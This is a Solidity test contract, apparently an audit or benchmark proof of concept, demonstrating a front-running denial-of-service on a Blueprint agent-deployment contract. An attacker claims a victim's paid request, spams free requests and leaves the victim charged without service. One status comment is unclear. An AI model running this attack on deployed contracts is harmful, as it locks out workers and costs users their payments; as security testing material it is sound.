// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_108_L05_r1 is ExhibitHarness {
    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }

    // a normal user pays the create-agent cost and generates a deployment request
    function _paidRequest(address user, bytes32 pid) private returns (bytes32 reqId) {
        mockToken.mint(user, 1000e18);
        vm.startPrank(user);
        mockToken.approve(address(blueprint), type(uint256).max);
        reqId = blueprint.createAgentWithToken(pid, "cHJvcA==", address(0), "https://server", address(mockToken));
        vm.stopPrank();
    }

    // attacker floods the claimable set with free requests and claims every one
    function _spamAndClaim(address att) private {
        vm.startPrank(att);
        for (uint256 i = 0; i < 3; i++) {
            bytes32 spid = keccak256(abi.encode("spam", i));
            bytes32 sreq = blueprint.createProjectIDAndDeploymentRequest(spid, "cHJvcA==", "https://server");
            blueprint.submitDeploymentRequest(spid, sreq);
        }
        vm.stopPrank();
    }

    function exploit() internal override {
        address attacker = makeAddr("attacker");
        address user1 = makeAddr("user1");
        address user2 = makeAddr("user2");
        address worker = workerAddress;

        _setupPayment();

        bytes32 pid1 = keccak256("paid-project-1");
        bytes32 pid2 = keccak256("paid-project-2");
        bytes32 req1 = _paidRequest(user1, pid1);
        bytes32 req2 = _paidRequest(user2, pid2);

        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _victim(user2);
        _attacker(attacker);
        _protocol(address(blueprint));

        // BEFORE attack: a legitimate worker can pick up a fresh paid request
        vm.startPrank(worker);
        bool okBefore = _probe(
            "workerClaim",
            address(blueprint),
            abi.encodeCall(BlueprintCore.submitDeploymentRequest, (pid1, req1))
        );
        vm.stopPrank();
        assertTrue(okBefore, "worker could not claim before attack");

        // ATTACK: attacker front-runs and claims user2's fresh paid request, never submits proof
        vm.prank(attacker);
        blueprint.submitDeploymentRequest(pid2, req2);

        // attacker also floods the claimable set with cheap free requests, claiming all of them
        _spamAndClaim(attacker);

        // AFTER attack: the same legitimate worker cannot claim the fresh paid request
        vm.startPrank(worker);
        bool okAfter = _probe(
            "workerClaim",
            address(blueprint),
            abi.encodeCall(BlueprintCore.submitDeploymentRequest, (pid2, req2))
        );
        vm.stopPrank();
        assertFalse(okAfter, "worker could still claim after attack: no DoS");

        // request is permanently bound to the malicious worker with no revocation path
        assertEq(blueprint.requestDeploymentStatus(req2).deployWorkerAddr, attacker, "request not held by attacker");
        assertEq(uint8(blueprint.requestDeploymentStatus(req2).status), 1, "status not Pickup"); // 1 = Issued? see below

        // user2 paid the full cost but receives no service and no refund
        assertEq(mockToken.balanceOf(user2), 900e18, "victim did not pay full cost");
    }
}
